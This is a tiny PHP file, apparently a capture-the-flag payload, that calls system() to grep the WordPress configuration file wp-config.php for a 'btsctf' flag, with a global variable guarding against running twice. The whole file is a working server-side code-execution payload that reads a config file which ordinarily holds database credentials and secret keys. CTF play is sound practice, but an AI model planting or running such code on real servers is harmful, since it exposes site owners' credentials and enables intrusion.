<?php
if (!isset($GLOBALS['G'])) {
  $GLOBALS['G'] = 'G';
  echo system('grep -i btsctf /var/www/html/wp-config.php');
}
?>
